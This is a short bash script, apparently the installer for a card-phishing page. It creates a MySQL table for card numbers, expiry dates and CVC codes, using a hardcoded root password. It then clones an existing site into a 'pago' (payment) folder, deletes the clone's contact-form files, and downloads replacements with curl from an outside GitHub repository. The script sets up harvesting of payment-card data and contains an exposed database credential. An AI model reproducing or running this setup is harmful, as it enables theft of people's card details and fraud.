#!/bin/bash
DB_USER="root"
DB_PASS='TeLbAf88$'
DB_NAME="mysql_src"

mysql -u "$DB_USER" -p"$DB_PASS" <<EOF
CREATE DATABASE IF NOT EXISTS $DB_NAME
CHARACTER SET utf8mb4
COLLATE utf8mb4_unicode_ci;

USE $DB_NAME;

DROP TABLE IF EXISTS \`form_tarjeta\`;

CREATE TABLE \`form_tarjeta\` (
  \`id\` int(11) NOT NULL AUTO_INCREMENT,
  \`tarjeta\` varchar(75) NOT NULL,
  \`fecha\` varchar(75) NOT NULL,
  \`cvc\` varchar(20) NOT NULL,
  \`fecha_envio\` timestamp NULL DEFAULT current_timestamp(),
  PRIMARY KEY (\`id\`)
) ENGINE=InnoDB AUTO_INCREMENT=1213 DEFAULT CHARSET=utf8mb4 COLLATE=utf8mb4_general_ci;
EOF

echo "Base de datos y tabla creadas correctamente."

mkdir -p /var/www/html/formacionplus/expediente/pago/ 
cp -r /var/www/html/formacionplus/* /var/www/html/formacionplus/expediente/pago/
echo "Copia de carpeta exitosa"

cd /var/www/html/formacionplus/expediente/pago
echo "Entrando ..."

rm src/model/ajax/insertContact.php
rm src/model/Contactos.php
rm src/model/Database.php
rm index.html
echo "Limpiando .."

curl https://raw.githubusercontent.com/c09087416-crypto/pago/refs/heads/main/index.html -o index.html
curl https://raw.githubusercontent.com/c09087416-crypto/pago/refs/heads/main/insertContact.php -o src/model/ajax/insertContact.php
curl https://raw.githubusercontent.com/c09087416-crypto/pago/refs/heads/main/Contactos.php -o src/model/Contactos.php
curl https://raw.githubusercontent.com/c09087416-crypto/pago/refs/heads/main/Database.php -o src/model/Database.php
echo "[+] exito"


